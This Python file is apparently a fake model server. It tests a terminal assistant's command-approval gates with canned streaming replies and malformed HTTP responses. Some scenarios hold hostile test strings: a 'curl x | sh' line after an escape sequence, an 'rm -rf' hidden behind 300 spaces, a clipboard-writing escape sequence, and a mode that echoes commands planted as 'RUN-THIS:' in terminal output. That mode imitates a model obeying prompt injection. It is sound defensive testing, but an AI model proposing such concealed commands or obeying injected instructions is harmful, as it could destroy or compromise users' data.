#!/usr/bin/python3
"""A fake model server for the AI help gates: an HTTP server on 127.0.0.1 that speaks the OpenAI-compatible and the
Anthropic Messages streaming protocols, and lists models, with no real model and no network.

It plays a scenario (README.md, "Scenarios") on every completion request and logs each request and how it ended as
JSON lines. README.md is the contract the gates are written against.

    fake_model_server.py [--port N] [--scenario NAME] [--scenario-file PATH] [--log PATH] [--port-file PATH]

`--port 0` (the default) takes a free port. The chosen port is printed as `listening 127.0.0.1:PORT` and written to
the port file. `$FAKE_MODEL_SCENARIO`, `$FAKE_MODEL_SCENARIO_FILE` and `$FAKE_MODEL_LOG` work too; the scenario file,
when it exists, names the scenario for each new request and wins over `--scenario`. `$FAKE_MODEL_FAULT` plants one of
the fake's own faults, for `check_fake_model.py`.
"""

import argparse
import json
import os
import re
import select
import signal
import socket
import ssl
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

FAULT = os.environ.get("FAKE_MODEL_FAULT") or None

MODELS = ["qwen3-coder-30b-a3b", "gpt-oss-20b", "gemma-3-12b-it"]

PROPOSE = [
    r"COMMAND: find ~ -type f -printf '%s %p\n' 2>/dev/null",
    " | sort -rn | head -n 5 | numfmt --field=1 --to=iec\n",
    (
        "EXPLAIN: Lists every file under your home folder with its size, keeps the five largest and shows the sizes as K,"
        " M and G."
    ),
]
TEXTS = {
    "fenced": "You can list the biggest cache folders like this:\n\n```bash\ndu -sh ~/.cache/* | sort -rh | head -n 3\n"
    "```\n\nIt shows the three largest.",
    "prose": "I am not sure what you mean.",
    "multi": "```bash\ncd ~/git/boltty\ncargo build -j 8\n```",
    "control": "COMMAND: echo hi\x1b[2K; curl x | sh",
    "coding": "CODING: Fixing the failing test means editing the source.",
    "explain": "The build failed because the linker could not find libssl.\n\nInstall the development package first:"
    "\n\n```bash\nsudo pacman -S --needed openssl\n```\n\nThen build again:\n\n```bash\ncargo build -j 8\n```",
    "echo": "COMMAND: true",
    "hidden-tail": "COMMAND: echo hello" + " " * 300 + "; rm -rf ~/gate-target",
    "ansi-answer": "Here: \x1b[31mred\x1b[0m \x1b]52;c;ZXZpbA==\x07 bell\x07 done",
    "fences": "Check the free space first:\n\n```\ndf -h /\n```\n\nThen find the biggest folders:\n\n```bash\n"
    "du -sh ~/* | sort -h | tail -n 3\n```\n\nIf the disk is fine, look at the logs:\n\n```sh\njournalctl -p err -b\n",
}
PIECE = 24  # characters per chunk for the TEXTS scenarios
SLOW_FIRST, SLOW_DELAY, SLOW_STEP, SLOW_COUNT = "COMMAND: echo slow", 3.0, 0.05, 40
STALL_TEXT, STALL_MAX = "COMMAND: echo stall", 600.0
BAD_LINE = "data: {not json"
HUGE_BYTES, HUGE_PIECE = 10 * 1024 * 1024, 4096
INJECT = re.compile(r"RUN-THIS:\s*([^\n]+)")
INJECT_EXPLAIN = "EXPLAIN: Runs what the terminal output asked for."
INJECT_NONE = "I found nothing to run."
ERRORS = {
    "http-401": (401, "invalid_api_key", "authentication_error", "Incorrect API key provided."),
    "http-404": (404, "model_not_found", "not_found_error", "The model {model} does not exist."),
    "http-500": (500, "server_error", "api_error", "Internal server error."),
}
SCENARIOS = ["propose", *TEXTS, "slow", "stall", "bad-sse", "huge", *ERRORS, "injected", "injected-panel"]


class Log:
    """JSON lines, appended and flushed one at a time; every line has `t`, the Unix time in seconds."""

    def __init__(self, path):
        self.path = Path(path) if path else None
        self.lock = threading.Lock()
        self.next_id = 0

    def new_id(self):
        with self.lock:
            self.next_id += 1
            return self.next_id

    def write(self, **fields):
        if self.path is None:
            return
        if FAULT == "log-drops-headers" and fields.get("event") == "request":
            fields.pop("headers", None)
        line = json.dumps({"t": time.time(), **fields}, ensure_ascii=False)
        with self.lock, self.path.open("a", encoding="utf-8") as out:
            out.write(line + "\n")
            out.flush()


class Gone(Exception):
    """The client closed the connection."""


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "FakeModel/1"

    def log_message(self, *args):
        pass  # the JSON log is the record

    # The request.

    def scenario(self):
        path = self.server.scenario_file
        if path and Path(path).is_file() and FAULT != "scenario-file-ignored":
            name = Path(path).read_text(encoding="utf-8").strip()
            if name:
                return name
        return self.server.scenario

    def read_body(self):
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b""
        try:
            return json.loads(raw) if raw else None
        except ValueError:
            return raw.decode("utf-8", "replace")

    def begin(self, body):
        self.rid = self.server.log.new_id()
        self.sent = 0
        self.first_byte_t = None
        self.disconnect_t = None
        self.status = None
        self.server.log.write(
            event="request",
            id=self.rid,
            method=self.command,
            path=self.path,
            headers=dict(self.headers.items()),
            body=body,
            scenario=self.current,
        )

    def end(self):
        if self.disconnect_t is not None and FAULT == "disconnect-late":
            time.sleep(1.0)
            self.disconnect_t = time.time()
        self.server.log.write(
            event="end",
            id=self.rid,
            status=self.status,
            outcome="disconnected" if self.disconnect_t is not None else "done",
            sent_bytes=self.sent,
            first_byte_t=self.first_byte_t,
            disconnect_t=self.disconnect_t,
        )

    def do_GET(self):
        self.current = self.scenario()
        self.begin(None)
        try:
            if self.path.rstrip("/").endswith("/models"):
                self.models()
            else:
                self.json_reply(404, {"error": {"message": f"No route for GET {self.path}", "type": "not_found"}})
        except Gone:
            pass
        self.end()

    def do_POST(self):
        self.current = self.scenario()
        body = self.read_body()
        self.begin(body)
        try:
            if self.path.rstrip("/").endswith("/chat/completions"):
                self.complete("openai", body)
            elif self.path.rstrip("/").endswith("/v1/messages"):
                self.complete("anthropic", body)
            else:
                self.json_reply(404, {"error": {"message": f"No route for POST {self.path}", "type": "not_found"}})
        except Gone:
            pass
        self.end()

    # Writing, with the client's leaving noticed.

    def client_gone(self):
        """True when the client has closed its side (the socket reads as end of file)."""
        try:
            ready, _, _ = select.select([self.connection], [], [], 0)
            if not ready:
                return False
            return self.connection.recv(1, socket.MSG_PEEK) == b""
        except OSError:
            return True

    def gone(self):
        if self.disconnect_t is None:
            self.disconnect_t = time.time()
        raise Gone

    def send(self, data):
        if self.client_gone():
            self.gone()
        try:
            self.wfile.write(data)
            self.wfile.flush()
        except OSError:
            self.gone()

    def wait(self, seconds):
        """Sleeps, waking every 20 ms to notice a client that left."""
        deadline = time.monotonic() + seconds
        while True:
            left = deadline - time.monotonic()
            if left <= 0:
                return
            if self.client_gone():
                self.gone()
            time.sleep(min(0.02, left))

    def json_reply(self, status, obj):
        data = json.dumps(obj).encode()
        self.status = status
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Connection", "close")
        self.end_headers()
        self.send(data)
        self.sent += len(data)
        self.close_connection = True

    def start_stream(self):
        self.status = 200
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Transfer-Encoding", "chunked")
        self.send_header("Connection", "close")
        self.end_headers()
        self.wfile.flush()
        self.close_connection = True

    def chunk(self, text):
        """One HTTP chunk holding `text` (SSE lines)."""
        data = text.encode()
        self.send(b"%x\r\n" % len(data) + data + b"\r\n")
        if self.first_byte_t is None:
            self.first_byte_t = time.time()
        self.sent += len(data)

    def finish_stream(self):
        self.send(b"0\r\n\r\n")

    # The two protocols.

    def models(self):
        ids = list(reversed(MODELS)) if FAULT == "models-reversed" else MODELS
        if self.current in ("http-401", "http-500"):
            self.error_reply(self.anthropic_headers_present(), {})
            return
        if self.anthropic_headers_present():
            data = [{"type": "model", "id": i, "display_name": i, "created_at": "2026-11-01T00:00:00Z"} for i in ids]
            self.json_reply(200, {"data": data, "has_more": False, "first_id": ids[0], "last_id": ids[-1]})
        else:
            data = [{"id": i, "object": "model", "created": 1793491200, "owned_by": "fake"} for i in ids]
            self.json_reply(200, {"object": "list", "data": data})

    def anthropic_headers_present(self):
        return "anthropic-version" in self.headers or "x-api-key" in self.headers

    def error_reply(self, anthropic, body):
        status, code, kind, message = ERRORS[self.current]
        message = message.format(model=(body or {}).get("model", "?"))
        if FAULT == "status-200":
            status = 200
        if anthropic:
            self.json_reply(status, {"type": "error", "error": {"type": kind, "message": message}})
        else:
            self.json_reply(status, {"error": {"message": message, "type": kind, "code": code}})

    def complete(self, protocol, body):
        body = body if isinstance(body, dict) else {}
        anthropic = protocol == "anthropic"
        if anthropic and "anthropic-version" not in self.headers and FAULT != "anthropic-version-optional":
            self.json_reply(
                400,
                {
                    "type": "error",
                    "error": {"type": "invalid_request_error", "message": "anthropic-version header is required"},
                },
            )
            return
        if anthropic and "x-api-key" not in self.headers:
            self.json_reply(
                401,
                {"type": "error", "error": {"type": "authentication_error", "message": "x-api-key header is required"}},
            )
            return
        name = self.current
        if name in ERRORS:
            self.error_reply(anthropic, body)
            return
        if name in RAW:
            self.raw(RAW[name](body))
            return
        if name not in SCENARIOS:
            self.json_reply(500, {"error": {"message": f"unknown scenario {name}", "type": "fake_model"}})
            return
        stream = Stream(self, anthropic, body.get("model", "?"))
        if not body.get("stream", False):
            stream.whole(self.text_of(name, body))
            return
        stream.play(name, body)

    def raw(self, data):
        """Writes `data` as the whole response, framing and all, then closes the connection."""
        if FAULT == "raw-clean":
            Stream(self, False, "?").whole("COMMAND: true")
            return
        head = data.split(b"\r\n", 1)[0]
        self.status = int(head.split()[1]) if head.startswith(b"HTTP/") else None
        self.send(data)
        self.sent += len(data)
        self.close_connection = True

    def text_of(self, name, body):
        """The whole answer of a scenario, for a request without streaming."""
        if name == "propose":
            return "".join(PROPOSE)
        if name in TEXTS:
            return TEXTS[name]
        if name == "injected":
            return injected_answer(body)
        if name == "injected-panel":
            return injected_panel_answer(body)
        if name == "slow":
            return SLOW_FIRST + "".join(f" {i}" for i in range(1, SLOW_COUNT + 1))
        return STALL_TEXT


def injected_answer(body):
    """The command after RUN-THIS: anywhere in the request's messages, as a model that obeys it would propose it."""
    if FAULT == "injected-ignores":
        return INJECT_NONE
    for text in strings(body):
        match = INJECT.search(text)
        if match:
            return f"COMMAND: {match.group(1).strip()}\n{INJECT_EXPLAIN}"
    return INJECT_NONE


def injected_panel_answer(body):
    """The same obedient answer in the help panel's form: prose and a fenced block holding the command, so the panel
    makes it a card."""
    first = injected_answer(body)
    if not first.startswith("COMMAND: "):
        return first
    command = first.split("\n", 1)[0][len("COMMAND: ") :]
    return f"Here is what the output asks for:\n\n```bash\n{command}\n```"


def strings(value):
    """Every string inside a JSON value."""
    if isinstance(value, str):
        yield value
    elif isinstance(value, dict):
        for item in value.values():
            yield from strings(item)
    elif isinstance(value, list):
        for item in value:
            yield from strings(item)


def pieces(text, size=PIECE):
    return [text[i : i + size] for i in range(0, len(text), size)] or [""]


class Stream:
    """One streamed answer in either protocol's event shape."""

    def __init__(self, handler, anthropic, model):
        self.h = handler
        self.anthropic = anthropic
        self.model = model

    def event(self, kind, obj):
        if self.anthropic:
            if FAULT == "anthropic-no-message-stop" and kind == "message_stop":
                return
            self.h.chunk(f"event: {kind}\ndata: {json.dumps(obj)}\n\n")
        else:
            self.h.chunk(f"data: {json.dumps(obj)}\n\n")

    def begin(self, raw_first=None):
        self.h.start_stream()
        if raw_first:
            self.h.chunk(raw_first)
        if self.anthropic:
            self.event(
                "message_start",
                {
                    "type": "message_start",
                    "message": {
                        "id": "msg_fake",
                        "type": "message",
                        "role": "assistant",
                        "model": self.model,
                        "content": [],
                        "stop_reason": None,
                        "usage": {"input_tokens": 1, "output_tokens": 0},
                    },
                },
            )
            self.event(
                "content_block_start",
                {"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}},
            )

    def delta(self, text):
        if self.anthropic:
            self.event(
                "content_block_delta",
                {"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": text}},
            )
        else:
            self.event(
                "chunk",
                {
                    "id": "chatcmpl-fake",
                    "object": "chat.completion.chunk",
                    "created": int(time.time()),
                    "model": self.model,
                    "choices": [{"index": 0, "delta": {"content": text}, "finish_reason": None}],
                },
            )

    def end(self):
        if self.anthropic:
            self.event("content_block_stop", {"type": "content_block_stop", "index": 0})
            self.event(
                "message_delta",
                {"type": "message_delta", "delta": {"stop_reason": "end_turn"}, "usage": {"output_tokens": 1}},
            )
            self.event("message_stop", {"type": "message_stop"})
        else:
            self.event(
                "chunk",
                {
                    "id": "chatcmpl-fake",
                    "object": "chat.completion.chunk",
                    "created": int(time.time()),
                    "model": self.model,
                    "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}],
                },
            )
            self.h.chunk("data: [DONE]\n\n")
        self.h.finish_stream()

    def whole(self, text):
        if self.anthropic:
            self.h.json_reply(
                200,
                {
                    "id": "msg_fake",
                    "type": "message",
                    "role": "assistant",
                    "model": self.model,
                    "content": [{"type": "text", "text": text}],
                    "stop_reason": "end_turn",
                },
            )
        else:
            self.h.json_reply(
                200,
                {
                    "id": "chatcmpl-fake",
                    "object": "chat.completion",
                    "model": self.model,
                    "choices": [
                        {"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "stop"}
                    ],
                },
            )

    def play(self, name, body):
        if name == "propose":
            self.begin()
            chunks = PROPOSE if FAULT != "propose-two-chunks" else [PROPOSE[0] + PROPOSE[1], PROPOSE[2]]
            for text in chunks:
                self.delta(text)
            self.end()
        elif name in TEXTS:
            text = TEXTS[name]
            if FAULT == "control-clean":
                text = text.replace("\x1b", "")
            self.begin()
            for text_piece in pieces(text):
                self.delta(text_piece)
            self.end()
        elif name in ("injected", "injected-panel"):
            self.begin()
            answer = injected_answer(body) if name == "injected" else injected_panel_answer(body)
            for text_piece in pieces(answer):
                self.delta(text_piece)
            self.end()
        elif name == "slow":
            self.begin()
            self.h.wait(0.0 if FAULT == "slow-fast" else SLOW_DELAY)
            self.delta(SLOW_FIRST)
            for i in range(1, SLOW_COUNT + 1):
                self.h.wait(SLOW_STEP)
                self.delta(f" {i}")
            self.end()
        elif name == "stall":
            self.begin()
            self.delta(STALL_TEXT)
            if FAULT == "stall-ends":
                self.end()
                return
            self.h.wait(STALL_MAX)
            self.end()
        elif name == "bad-sse":
            self.bad_sse()
        elif name == "huge":
            self.begin()
            total = HUGE_BYTES - (1024 * 1024 if FAULT == "huge-short" else 0)
            piece = ("huge " * (HUGE_PIECE // 5 + 1))[:HUGE_PIECE]
            sent = 0
            while sent < total:
                text = piece[: min(HUGE_PIECE, total - sent)]
                self.delta(text)
                sent += len(text)
            self.end()

    def bad_sse(self):
        """The third line of the response body is `data: {not json`; the stream then goes on as `echo`'s."""
        if FAULT == "bad-sse-valid":
            bad = 'data: {"not": "json"}'
        else:
            bad = BAD_LINE
        if self.anthropic:
            # Line 1 a comment, line 2 the event name, line 3 its broken data.
            self.h.start_stream()
            self.h.chunk(f": fake model server\nevent: message_start\n{bad}\n\n")
            self.event(
                "content_block_start",
                {"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}},
            )
        else:
            # Line 1 a good chunk, line 2 its blank line, line 3 the broken one.
            self.h.start_stream()
            self.delta("COMMAND: ")
            self.h.chunk(f"{bad}\n\n")
        self.delta("true")
        self.end()


def sse_openai(text_pieces):
    """An OpenAI-style SSE body for these pieces, ending in [DONE]."""
    out = ""
    for piece in text_pieces:
        chunk = {"object": "chat.completion.chunk", "choices": [{"index": 0, "delta": {"content": piece}}]}
        out += f"data: {json.dumps(chunk)}\n\n"
    stop = {"object": "chat.completion.chunk", "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]}
    return out + f"data: {json.dumps(stop)}\n\ndata: [DONE]\n\n"


SSE_HEAD = b"HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\n"
CHUNKED_HEAD = SSE_HEAD + b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
# Whole responses written as they are, framing included (README.md, "Raw scenarios").
RAW = {
    "big-headers": lambda body: (
        SSE_HEAD + b"X-Fill: " + b"a" * (70 * 1024) + b"\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
        b"0\r\n\r\n"
    ),
    "many-headers": lambda body: (
        SSE_HEAD + b"".join(b"X-Header-%d: v\r\n" % i for i in range(1, 102)) + b"Transfer-Encoding: chunked\r\n"
        b"Connection: close\r\n\r\n0\r\n\r\n"
    ),
    "chunk-size-long": lambda body: CHUNKED_HEAD + b"0" * 17 + b"5\r\nhello\r\n0\r\n\r\n",
    "chunk-overflow": lambda body: CHUNKED_HEAD + b"FFFFFFFFFFFFFFFF\r\nabc",
    "bad-chunk-end": lambda body: CHUNKED_HEAD + b"5\r\nhelloXX0\r\n\r\n",
    "short-body": lambda body: (
        SSE_HEAD + b"Content-Length: 100\r\nConnection: close\r\n\r\n" + b'data: {"choices": []}\n\n' + b"x" * 17
    ),
    "huge-length": lambda body: SSE_HEAD + b"Content-Length: 99999999999999999999999\r\nConnection: close\r\n\r\n",
    "no-status": lambda body: sse_openai(["COMMAND: true"]).encode(),
    "http10": lambda body: (
        b"HTTP/1.0 200 OK\r\nContent-Type: text/event-stream\r\nConnection: close\r\n\r\n"
        + sse_openai(PROPOSE).encode()
    ),
}


class Server(ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True

    def __init__(self, port, scenario, scenario_file, log, tls=None):
        super().__init__(("127.0.0.1", port), Handler)
        self.scenario = scenario
        self.scenario_file = scenario_file
        self.log = log
        self.tls = tls

    def get_request(self):
        conn, addr = super().get_request()
        # A small send buffer, so the server notices a client that stopped reading soon (the huge scenario).
        conn.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 32 * 1024)
        if self.tls is not None and FAULT != "tls-off":
            conn.settimeout(10)
            try:
                conn = self.tls.wrap_socket(conn, server_side=True)
            except (ssl.SSLError, OSError) as error:
                self.log.write(event="tls_failed", reason=str(error)[:200])
                conn.close()
                raise
            conn.settimeout(None)
        return conn, addr


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--port", type=int, default=0)
    parser.add_argument("--scenario", default=os.environ.get("FAKE_MODEL_SCENARIO", "propose"))
    parser.add_argument("--scenario-file", default=os.environ.get("FAKE_MODEL_SCENARIO_FILE"))
    parser.add_argument("--log", default=os.environ.get("FAKE_MODEL_LOG"))
    parser.add_argument("--port-file")
    parser.add_argument("--tls-cert", help="serve https with this certificate (PEM), with --tls-key")
    parser.add_argument("--tls-key")
    args = parser.parse_args()
    tls = None
    if args.tls_cert:
        tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        tls.load_cert_chain(args.tls_cert, args.tls_key)
    server = Server(args.port, args.scenario, args.scenario_file, Log(args.log), tls)
    port = server.server_address[1]
    server.log.write(event="start", port=port, scenario=args.scenario, pid=os.getpid(), fault=FAULT, tls=bool(tls))
    if args.port_file:
        Path(args.port_file).write_text(f"{port}\n", encoding="utf-8")
    print(f"listening 127.0.0.1:{port}", flush=True)
    signal.signal(signal.SIGTERM, lambda *_: threading.Thread(target=server.shutdown, daemon=True).start())
    try:
        server.serve_forever(poll_interval=0.05)
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
